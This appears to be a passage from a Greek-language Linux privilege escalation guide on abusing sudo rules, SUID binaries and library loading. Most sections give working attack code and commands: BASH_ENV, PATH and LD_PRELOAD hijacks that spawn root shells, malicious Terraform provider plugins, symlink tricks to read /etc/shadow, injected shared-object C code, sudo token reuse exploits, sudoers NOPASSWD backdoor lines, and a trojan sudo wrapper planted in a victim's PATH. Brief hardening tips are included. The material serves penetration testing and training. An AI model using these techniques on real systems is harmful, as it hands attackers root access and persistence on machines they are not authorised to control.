### <span class="translation-source-anchor" id="το-bash_env-διατηρείται-μέσω-sudo-env_keep--root-shell"></span><span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>Το BASH_ENV διατηρείται μέσω του sudo env_keep → κέλυφος root

Αν το sudoers διατηρεί το `BASH_ENV` (π.χ. `Defaults env_keep+="ENV BASH_ENV"`), μπορείτε να αξιοποιήσετε τη συμπεριφορά εκκίνησης του Bash χωρίς διαδραστική λειτουργία για να εκτελέσετε αυθαίρετο κώδικα ως root κατά την κλήση μιας επιτρεπόμενης εντολής.<sup>[[24]](#references)</sup>

- Γιατί λειτουργεί: Για κελύφη χωρίς διαδραστική λειτουργία, το Bash αξιολογεί το `$BASH_ENV` και φορτώνει το αρχείο αυτό πριν εκτελέσει το script-στόχο. Πολλοί κανόνες sudo επιτρέπουν την εκτέλεση ενός script ή ενός shell wrapper. Αν το `BASH_ENV` διατηρείται από το sudo, το αρχείο σας φορτώνεται με προνόμια root.<sup>[[23]](#references)</sup>

- Προϋποθέσεις:
  - Ένας κανόνας sudo που μπορείτε να χρησιμοποιήσετε (οποιοσδήποτε στόχος καλεί το `/bin/bash` χωρίς διαδραστική λειτουργία ή οποιοδήποτε bash script).
  - Το `BASH_ENV` να περιλαμβάνεται στο `env_keep` (ελέγξτε με `sudo -l`).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Θωράκιση:
  - Αφαιρέστε τα `BASH_ENV` (και `ENV`) από το `env_keep`· προτιμήστε το `env_reset`.
  - Αποφύγετε τα shell wrappers για εντολές που επιτρέπονται μέσω sudo· χρησιμοποιήστε μόνο τα απολύτως απαραίτητα εκτελέσιμα.
  - Εξετάστε το ενδεχόμενο καταγραφής εισόδου/εξόδου του sudo και ειδοποιήσεων όταν χρησιμοποιούνται μεταβλητές περιβάλλοντος που διατηρούνται.

### <span class="translation-source-anchor" id="terraform-μέσω-sudo-με-διατηρημένο-home-env_reset"></span><span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Terraform μέσω sudo με διατηρούμενο HOME (!env_reset)

Όταν το sudo επιτρέπει την εκτέλεση του Terraform ως χρήστη με περισσότερα προνόμια, το `!env_reset` αποτελεί ένδειξη ότι πρέπει να ελέγξετε ποιες μεταβλητές περιβάλλοντος διατηρούνται πράγματι για τον συγκεκριμένο κανόνα. Επιβεβαιώστε την τιμή του `HOME` ή του `TF_CLI_CONFIG_FILE` που ισχύει στην πράξη, προτού θεωρήσετε ότι ένα `.terraformrc` ή `terraform.rc` στο οποίο μπορεί να γράψει ο χρήστης που καλεί την εντολή είναι το ενεργό αρχείο ρυθμίσεων του CLI. Μια καταχώριση `provider_installation.dev_overrides` έχει σημασία μόνο αν η προκαθορισμένη εντολή Terraform φορτώνει τον συγκεκριμένο provider και ο χρήστης που καλεί την εντολή μπορεί να τοποθετήσει το εκτελέσιμό του στον επιλεγμένο κατάλογο.<sup>[[25]](#references)</sup>

- Ορίστε για τον απαιτούμενο provider έναν κατάλογο με δυνατότητα εγγραφής και τοποθετήστε εκεί ένα κακόβουλο plugin με όνομα που αντιστοιχεί στον provider (π.χ. `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Το Terraform θα αποτύχει στη χειραψία του plugin Go, αλλά θα εκτελέσει το payload ως root πριν τερματιστεί, αφήνοντας πίσω του ένα SUID shell.

### <span class="translation-source-anchor" id="υπερισχύσεις-tf_var--παράκαμψη-επικύρωσης-symlink"></span><span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>Παράκαμψη επικύρωσης symlink με αντικαταστάσεις TF_VAR

Οι μεταβλητές του Terraform μπορούν να δοθούν μέσω μεταβλητών περιβάλλοντος `TF_VAR_<name>`, εφόσον ο συγκεκριμένος κανόνας sudo τις διατηρεί. Η **ανάγνωση** μέσω symlink στην πηγή απαιτεί επίσης έναν provider που ακολουθεί τον σύνδεσμο και αντιγράφει το προστατευμένο αποτέλεσμα σε προορισμό αναγνώσιμο από τον χρήστη που εκτελεί την εντολή. Η **εγγραφή** μέσω symlink στον προορισμό απαιτεί, ξεχωριστά, μια καταχώριση προορισμού που ελέγχεται από τον χρήστη που εκτελεί την εντολή και έναν provider με αυξημένα προνόμια που ακολουθεί τον σύνδεσμο κατά την εγγραφή· μια προγραμματισμένη εργασία που εκτελείται αργότερα είναι μόνο μία πιθανή συνέπεια. Εξετάστε την ακριβή άδεια sudo, τα σχετικά αρχεία `.tf`, την επιλεγμένη διαμόρφωση CLI και την ιδιοκτησία των διαδρομών με εντολές μόνο για ανάγνωση, όπως `sudo -l`, `stat` και `readlink`, πριν δοκιμάσετε οποιαδήποτε από τις δύο μεθόδους. Ανεπαρκείς λεξικοί έλεγχοι όπως `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")` δεν επιλύουν τα symlinks:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Το Terraform επιλύει το symlink και αντιγράφει το πραγματικό `/root/root.txt` σε έναν προορισμό που μπορεί να διαβάσει ο επιτιθέμενος. Η ίδια προσέγγιση μπορεί να χρησιμοποιηθεί για **εγγραφή** σε διαδρομές με αυξημένα προνόμια, δημιουργώντας εκ των προτέρων symlinks στον προορισμό (π.χ. με το symlink να δείχνει στη διαδρομή προορισμού του provider μέσα στο `/etc/cron.d/`).

### requiretty / !requiretty

Σε ορισμένες παλαιότερες διανομές, το sudo μπορεί να ρυθμιστεί με `requiretty`, το οποίο επιβάλλει την εκτέλεση του sudo μόνο από διαδραστικό TTY. Αν έχει οριστεί `!requiretty` (ή αν η επιλογή απουσιάζει), το sudo μπορεί να εκτελεστεί από μη διαδραστικά περιβάλλοντα, όπως reverse shells, εργασίες cron ή scripts.

```bash
Defaults !requiretty
```

Αυτό δεν αποτελεί από μόνο του άμεση ευπάθεια, αλλά διευρύνει τις περιπτώσεις στις οποίες μπορούν να χρησιμοποιηθούν καταχρηστικά κανόνες sudo χωρίς να απαιτείται πλήρες PTY.

### <span class="translation-source-anchor" id="sudo-env_keeppath--μη-ασφαλές-secure_path--path-hijack"></span><span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / μη ασφαλές secure_path → κατάχρηση του PATH

Αν το `sudo -l` εμφανίζει `env_keep+=PATH` ή ένα `secure_path` που περιέχει καταχωρίσεις στις οποίες μπορεί να γράψει ο επιτιθέμενος (π.χ. `/home/<user>/bin`), μια εξωτερική εντολή χωρίς πλήρη διαδρομή μέσα στον στόχο που επιτρέπεται από το sudo μπορεί να αντικατασταθεί από μια ομώνυμη εντολή.<sup>[[3]](#references)</sup> Η απουσία ενός ενεργού `secure_path` αξίζει επίσης να εξεταστεί **αν** το περιβάλλον sudo της εντολής διατηρεί ένα `PATH` που ελέγχεται από εκείνον που την καλεί· η απουσία από μόνη της δεν αποδεικνύει ότι συμβαίνει αυτό. Διαβάστε το επιτρεπόμενο script χωρίς να το εκτελέσετε και, στη συνέχεια, επαληθεύστε τον ακριβή κανόνα RunAs και ορισμάτων, την ενεργή διαδρομή αναζήτησης εντολών και την ύπαρξη ενός καταλόγου που προηγείται σε αυτήν, είναι εγγράψιμος και προσπελάσιμος, και περιέχει το όνομα της εντολής. Η απαίτηση ελέγχου ταυτότητας, το `NOEXEC`, οι ενσωματωμένες εντολές του shell και οι απόλυτες διαδρομές εντολών μπορούν να αλλάξουν το αποτέλεσμα.

- Απαιτήσεις: ένας κανόνας sudo (συχνά `NOPASSWD`) που εκτελεί ένα script/δυαδικό αρχείο το οποίο καλεί εντολές χωρίς απόλυτες διαδρομές (`free`, `df`, `ps` κ.λπ.) και μια εγγράψιμη καταχώριση στο PATH στην οποία γίνεται πρώτη η αναζήτηση.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="παράκαμψη-διαδρομών-κατά-την-εκτέλεση-μέσω-sudo"></span><span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Παράκαμψη περιορισμών διαδρομών κατά την εκτέλεση με sudo
**Μεταβείτε** σε άλλα αρχεία για να τα διαβάσετε ή χρησιμοποιήστε **συμβολικούς συνδέσμους**. Για παράδειγμα, στο αρχείο sudoers: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

Αν χρησιμοποιείται ένας **χαρακτήρας μπαλαντέρ** (\*), είναι ακόμη πιο εύκολο:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Αντίμετρα**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="εντολή-sudosuid-binary-χωρίς-διαδρομή-εντολής"></span><span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Εντολή sudo/εκτελέσιμο SUID χωρίς διαδρομή εντολής

Αν δοθεί **δικαίωμα sudo** για μία μόνο εντολή **χωρίς να καθορίζεται η διαδρομή της**: _hacker10 ALL= (root) less_ μπορείτε να το εκμεταλλευτείτε αλλάζοντας τη μεταβλητή PATH

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Αυτή η τεχνική μπορεί επίσης να χρησιμοποιηθεί αν ένα εκτελέσιμο αρχείο **suid** **εκτελεί μια άλλη εντολή χωρίς να προσδιορίζει τη διαδρομή της (ελέγχετε πάντα με το** _**strings**_ **το περιεχόμενο ενός ασυνήθιστου εκτελέσιμου αρχείου SUID)**.

[Παραδείγματα payload προς εκτέλεση.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-με-διαδρομή-εντολής"></span><span class="translation-source-anchor" id="suid-binary-with-command-path"></span>Εκτελέσιμο αρχείο SUID με διαδρομή εντολής

Αν το εκτελέσιμο αρχείο **suid** **εκτελεί μια άλλη εντολή προσδιορίζοντας τη διαδρομή της**, τότε μπορείτε να δοκιμάσετε να **εξαγάγετε μια συνάρτηση** με το ίδιο όνομα με την εντολή που καλεί το αρχείο suid.

Για παράδειγμα, αν ένα εκτελέσιμο αρχείο suid καλεί το _**/usr/sbin/service apache2 start**_, πρέπει να δοκιμάσετε να δημιουργήσετε τη συνάρτηση και να την εξαγάγετε:

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Στη συνέχεια, όταν καλέσετε το δυαδικό αρχείο με SUID, θα εκτελεστεί αυτή η συνάρτηση

### <span class="translation-source-anchor" id="προσαρμοσμένοι-suid-wrappers-αντιγραφής"></span><span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Προσαρμοσμένα προγράμματα-περιβλήματα αντιγραφής με SUID

Ένα βοηθητικό πρόγραμμα με SUID, ιδιοκτησίας του root, που δέχεται διαδρομές προέλευσης και προορισμού μπορεί να διασχίσει δύο διαφορετικά όρια εμπιστοσύνης. Αν κατασκευάζει μια εντολή shell από οποιοδήποτε από τα δύο ορίσματα (για παράδειγμα, περνώντας μια κατασκευασμένη εντολή `cp` στη `system()`), οι μεταχαρακτήρες του shell ενδέχεται να εκτελέσουν άλλη εντολή με τα ενεργά του προνόμια. Ακόμη κι αν καλεί το `cp` με ασφάλεια, χωρίς shell, ένας προορισμός χωρίς περιορισμούς μπορεί να επιτρέψει την εγγραφή σε οποιοδήποτε αρχείο με αυξημένα προνόμια, όπως το `/etc/passwd`. Ελέγξτε τον τρόπο χειρισμού των ορισμάτων από το πρόγραμμα-περίβλημα, τη συμπεριφορά του ενεργού UID, τους περιορισμούς προορισμού και το κατά πόσον το αντιγραμμένο αρχείο διατηρεί περιεχόμενο που ελέγχεται από τον χρήστη που το κάλεσε· ένα γενικό σφάλμα του `cp` ή η παρουσία του bit SUID από μόνα τους δεν αποδεικνύουν καμία από τις δύο περιπτώσεις. Καταγράψτε το δυαδικό αρχείο και τα δικαιώματά του παθητικά πριν από οποιαδήποτε χειροκίνητη δοκιμή.

### <span class="translation-source-anchor" id="εγγράψιμο-script-που-εκτελείται-από-suid-wrapper"></span><span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>Εγγράψιμο script που εκτελείται από πρόγραμμα-περίβλημα με SUID

Μια συνηθισμένη εσφαλμένη ρύθμιση προσαρμοσμένης εφαρμογής είναι ένα δυαδικό πρόγραμμα-περίβλημα με SUID, ιδιοκτησίας του root, που εκτελεί ένα script, ενώ το ίδιο το script είναι εγγράψιμο από χρήστες με χαμηλά προνόμια.

Τυπικό μοτίβο:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

Αν το `/usr/local/bin/backup.sh` είναι εγγράψιμο, μπορείτε να προσθέσετε εντολές payload στο τέλος του και στη συνέχεια να εκτελέσετε το SUID wrapper:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Γρήγοροι έλεγχοι:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Αυτή η διαδρομή επίθεσης είναι ιδιαίτερα συνηθισμένη σε wrapper scripts «συντήρησης»/«δημιουργίας αντιγράφων ασφαλείας» που παρέχονται στο `/usr/local/bin`.

### LD_PRELOAD & **LD_LIBRARY_PATH**

Η μεταβλητή περιβάλλοντος **LD_PRELOAD** χρησιμοποιείται για να καθορίσει μία ή περισσότερες κοινόχρηστες βιβλιοθήκες (αρχεία .so) που θα φορτωθούν από τον loader πριν από όλες τις άλλες, συμπεριλαμβανομένης της τυπικής βιβλιοθήκης C (`libc.so`). Αυτή η διαδικασία είναι γνωστή ως προφόρτωση βιβλιοθήκης.

Ωστόσο, για να διατηρηθεί η ασφάλεια του συστήματος και να αποτραπεί η εκμετάλλευση αυτής της δυνατότητας, ιδίως με εκτελέσιμα αρχεία **suid/sgid**, το σύστημα επιβάλλει ορισμένες προϋποθέσεις:

- Ο loader αγνοεί τη μεταβλητή **LD_PRELOAD** για εκτελέσιμα αρχεία στα οποία το πραγματικό αναγνωριστικό χρήστη (_ruid_) δεν ταιριάζει με το ενεργό αναγνωριστικό χρήστη (_euid_).
- Για εκτελέσιμα αρχεία με suid/sgid, προφορτώνονται μόνο βιβλιοθήκες που βρίσκονται σε τυπικές διαδρομές και έχουν επίσης suid/sgid.

Κλιμάκωση προνομίων μπορεί να συμβεί αν έχετε τη δυνατότητα να εκτελείτε εντολές με `sudo` και η έξοδος του `sudo -l` περιλαμβάνει τη δήλωση **env_keep+=LD_PRELOAD**. Αυτή η ρύθμιση επιτρέπει στη μεταβλητή περιβάλλοντος **LD_PRELOAD** να διατηρείται και να αναγνωρίζεται ακόμη και όταν οι εντολές εκτελούνται με `sudo`, οδηγώντας ενδεχομένως στην εκτέλεση αυθαίρετου κώδικα με αυξημένα προνόμια.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

Αποθηκεύστε ως **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Στη συνέχεια **μεταγλωττίστε το** χρησιμοποιώντας:

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

Τέλος, **κλιμακώστε τα προνόμια** εκτελώντας

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> Μια παρόμοια κλιμάκωση προνομίων μπορεί να αξιοποιηθεί αν ο επιτιθέμενος ελέγχει τη μεταβλητή περιβάλλοντος **LD_LIBRARY_PATH**, επειδή ελέγχει τη διαδρομή στην οποία θα αναζητηθούν οι βιβλιοθήκες.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>SUID Binary – έγχυση .so

Όταν συναντάτε ένα binary με δικαιώματα **SUID** που φαίνεται ασυνήθιστο, είναι καλή πρακτική να ελέγχετε αν φορτώνει σωστά τα αρχεία **.so**. Αυτό μπορεί να ελεγχθεί εκτελώντας την ακόλουθη εντολή:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

Για παράδειγμα, η εμφάνιση ενός σφάλματος όπως το _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (No such file or directory)"_ υποδηλώνει πιθανή δυνατότητα εκμετάλλευσης.

Για να το εκμεταλλευτεί κανείς, θα δημιουργούσε ένα αρχείο C, για παράδειγμα το _"/path/to/.config/libcalc.c"_, με τον ακόλουθο κώδικα:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Αυτός ο κώδικας, αφού μεταγλωττιστεί και εκτελεστεί, αποσκοπεί στην ανύψωση προνομίων τροποποιώντας τα δικαιώματα αρχείων και εκτελώντας ένα shell με αυξημένα προνόμια.

Μεταγλωττίστε το παραπάνω αρχείο C σε ένα κοινόχρηστο αντικείμενο (.so) με:

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

Τέλος, η εκτέλεση του επηρεαζόμενου SUID binary θα πρέπει να ενεργοποιήσει το exploit, επιτρέποντας ενδεχομένως την παραβίαση του συστήματος.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Υποκλοπή κοινόχρηστου αντικειμένου

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Τώρα που βρήκαμε ένα SUID binary που φορτώνει μια βιβλιοθήκη από έναν φάκελο στον οποίο μπορούμε να γράψουμε, ας δημιουργήσουμε τη βιβλιοθήκη σε αυτόν τον φάκελο με το απαιτούμενο όνομα:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

Αν εμφανιστεί κάποιο σφάλμα όπως το εξής

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

αυτό σημαίνει ότι η βιβλιοθήκη που δημιουργήσατε πρέπει να έχει μια συνάρτηση με όνομα `a_function_name`.

### GTFOBins

Το [**GTFOBins**](https://gtfobins.github.io) είναι μια επιμελημένη λίστα εκτελέσιμων αρχείων Unix που ένας επιτιθέμενος μπορεί να εκμεταλλευτεί για να παρακάμψει τοπικούς περιορισμούς ασφαλείας. Το [**GTFOArgs**](https://gtfoargs.github.io/) είναι το αντίστοιχο για περιπτώσεις όπου μπορείτε **μόνο να εισαγάγετε ορίσματα** σε μια εντολή.

Το project συγκεντρώνει νόμιμες λειτουργίες εκτελέσιμων αρχείων Unix που μπορούν να χρησιμοποιηθούν καταχρηστικά για έξοδο από περιορισμένα shells, κλιμάκωση ή διατήρηση αυξημένων προνομίων, μεταφορά αρχείων, εκκίνηση bind και reverse shells και διευκόλυνση άλλων εργασιών μετά την εκμετάλλευση.

> gdb -nx -ex '!sh' -ex quit\
> sudo mysql -e '! /bin/sh'\
> strace -o /dev/null /bin/sh\
> sudo awk 'BEGIN {system("/bin/sh")}'


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

Αν μπορείτε να εκτελέσετε την εντολή `sudo -l`, μπορείτε να χρησιμοποιήσετε το εργαλείο [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) για να ελέγξετε αν βρίσκει τρόπο εκμετάλλευσης κάποιου κανόνα sudo.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Επαναχρησιμοποίηση sudo tokens

Σε περιπτώσεις όπου έχετε **πρόσβαση sudo** αλλά όχι τον κωδικό πρόσβασης, μπορείτε να κλιμακώσετε τα προνόμιά σας **περιμένοντας να εκτελεστεί μια εντολή sudo και στη συνέχεια υποκλέπτοντας το token της συνεδρίας**.<sup>[[18]](#references)</sup>

Προϋποθέσεις για την κλιμάκωση προνομίων:

- Έχετε ήδη ένα shell ως χρήστης "_sampleuser_"
- Ο χρήστης "_sampleuser_" έχει **χρησιμοποιήσει το `sudo`** για να εκτελέσει κάτι **τα τελευταία 15 λεπτά** (από προεπιλογή, αυτή είναι η διάρκεια ισχύος του sudo token που μας επιτρέπει να χρησιμοποιούμε το `sudo` χωρίς να πληκτρολογούμε κωδικό πρόσβασης)
- Η τιμή που επιστρέφει η εντολή `cat /proc/sys/kernel/yama/ptrace_scope` είναι 0
- Το `gdb` είναι προσβάσιμο (μπορείτε να το ανεβάσετε)

(Μπορείτε να ενεργοποιήσετε προσωρινά το `ptrace_scope` με την εντολή `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` ή μόνιμα τροποποιώντας το `/etc/sysctl.d/10-ptrace.conf` και ορίζοντας `kernel.yama.ptrace_scope = 0`)

Αν πληρούνται όλες αυτές οι προϋποθέσεις, **μπορείτε να κλιμακώσετε τα προνόμιά σας χρησιμοποιώντας το:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- Το **πρώτο exploit** (`exploit.sh`) θα δημιουργήσει το εκτελέσιμο αρχείο `activate_sudo_token` στο _/tmp_. Μπορείτε να το χρησιμοποιήσετε για να **ενεργοποιήσετε το sudo token στη συνεδρία σας** (δεν θα αποκτήσετε αυτόματα root shell· εκτελέστε `sudo su`):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- Το **δεύτερο exploit** (`exploit_v2.sh`) θα δημιουργήσει ένα κέλυφος sh στο _/tmp_ **που ανήκει στον root και έχει setuid**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- Το **τρίτο exploit** (`exploit_v3.sh`) θα **δημιουργήσει ένα αρχείο sudoers** που καθιστά **τα sudo tokens μόνιμα και επιτρέπει σε όλους τους χρήστες να χρησιμοποιούν sudo**

```bash
bash exploit_v3.sh
sudo su
```

### /var/run/sudo/ts/\<Username>

Αν έχετε **δικαιώματα εγγραφής** στον φάκελο ή σε οποιοδήποτε από τα αρχεία που έχουν δημιουργηθεί μέσα σε αυτόν, μπορείτε να χρησιμοποιήσετε το εκτελέσιμο [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) για να **δημιουργήσετε ένα sudo token για έναν χρήστη και ένα PID**.\
Για παράδειγμα, αν μπορείτε να αντικαταστήσετε το αρχείο _/var/run/sudo/ts/sampleuser_ και έχετε ένα shell ως αυτός ο χρήστης με PID 1234, μπορείτε να **αποκτήσετε δικαιώματα sudo** χωρίς να χρειάζεται να γνωρίζετε τον κωδικό πρόσβασης, κάνοντας τα εξής:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

Το αρχείο `/etc/sudoers` και τα αρχεία μέσα στο `/etc/sudoers.d` καθορίζουν ποιος μπορεί να χρησιμοποιεί το `sudo` και με ποιον τρόπο. Αυτά τα αρχεία **από προεπιλογή μπορούν να διαβαστούν μόνο από τον χρήστη root και την ομάδα root**.\
**Αν** μπορείτε να **διαβάσετε** αυτό το αρχείο, ενδέχεται να μπορείτε να **αποκτήσετε ορισμένες ενδιαφέρουσες πληροφορίες**, ενώ αν μπορείτε να **γράψετε** σε οποιοδήποτε από αυτά τα αρχεία, θα μπορείτε να **αποκτήσετε αυξημένα δικαιώματα**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

Αν μπορείτε να γράψετε, μπορείτε να καταχραστείτε αυτό το δικαίωμα.

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Ένας ακόμη τρόπος κατάχρησης αυτών των δικαιωμάτων:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

Υπάρχουν εναλλακτικές του εκτελέσιμου `sudo`, όπως το `doas` για το OpenBSD. Θυμηθείτε να ελέγξετε τη ρύθμισή του στο `/etc/doas.conf`

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

Αν το `doas` επιτρέπει τη χρήση ενός editor ή interpreter, ελέγξτε για τρόπους διαφυγής τύπου GTFOBins:

```bash
doas vim
:!/bin/sh
```

Ένας κανόνας `doas` που επιτρέπει την εκτέλεση ως root του αρχικού `dstat` που βασίζεται σε Python αξίζει επίσης έλεγχο των διαδρομών των plugins. Το [εγχειρίδιό](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) του και ο [πηγαίος κώδικας](https://github.com/dstat-real/dstat/blob/master/dstat) αναφέρουν τα `/usr/share/dstat/` και `/usr/local/share/dstat/` μεταξύ των τοποθεσιών για plugins `dstat_*.py`. Αν ο τρέχων χρήστης μπορεί να γράψει σε μια τοποθεσία που χρησιμοποιείται πράγματι από την εγκατεστημένη έκδοση και να την προσπελάσει, ένα επιλεγμένο plugin ενδέχεται να εκτελεστεί με την ταυτότητα RunAs του `doas`. Επιβεβαιώστε τον ισχύοντα κανόνα, τον τρόπο αναζήτησης plugins στη συγκεκριμένη έκδοση, τα δικαιώματα ή τα ACLs του καταλόγου και των γονικών καταλόγων, καθώς και το αν ο καλών μπορεί να επιλέξει plugin· ένας κανόνας `dstat` ή ένας εγγράψιμος κατάλογος από μόνος του αποτελεί απλώς ένδειξη. Άλλες υλοποιήσεις του `dstat` μπορεί να χρησιμοποιούν διαφορετικά συστήματα plugins. Ελέγξτε τα μεταδεδομένα παθητικά, χωρίς να φορτώσετε plugin.

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Υφαρπαγή του Sudo

Αν γνωρίζετε ότι ένας **χρήστης συνδέεται συνήθως σε ένα μηχάνημα και χρησιμοποιεί το `sudo`** για να κλιμακώσει τα προνόμιά του και έχετε αποκτήσει shell στο περιβάλλον αυτού του χρήστη, μπορείτε να **δημιουργήσετε ένα νέο εκτελέσιμο sudo** που θα εκτελέσει τον κώδικά σας ως root και έπειτα την εντολή του χρήστη. Στη συνέχεια, **τροποποιήστε το $PATH** στο περιβάλλον του χρήστη (για παράδειγμα, προσθέτοντας τη νέα διαδρομή στο .bash_profile), ώστε όταν ο χρήστης εκτελέσει το sudo, να εκτελεστεί το δικό σας εκτελέσιμο sudo.

Σημειώστε ότι, αν ο χρήστης χρησιμοποιεί διαφορετικό shell (όχι bash), θα χρειαστεί να τροποποιήσετε άλλα αρχεία για να προσθέσετε τη νέα διαδρομή. Για παράδειγμα, το[ sudo-piggyback](https://github.com/APTy/sudo-piggyback) τροποποιεί τα `~/.bashrc`, `~/.zshrc`, `~/.bash_profile`. Μπορείτε να βρείτε άλλο ένα παράδειγμα στο [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

Ή εκτελώντας κάτι όπως:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Κοινόχρηστη βιβλιοθήκη

### ld.so

Το αρχείο `/etc/ld.so.conf` υποδεικνύει **πού βρίσκονται τα αρχεία ρυθμίσεων που φορτώνονται**. Συνήθως, αυτό το αρχείο περιέχει την ακόλουθη διαδρομή: `include /etc/ld.so.conf.d/*.conf`

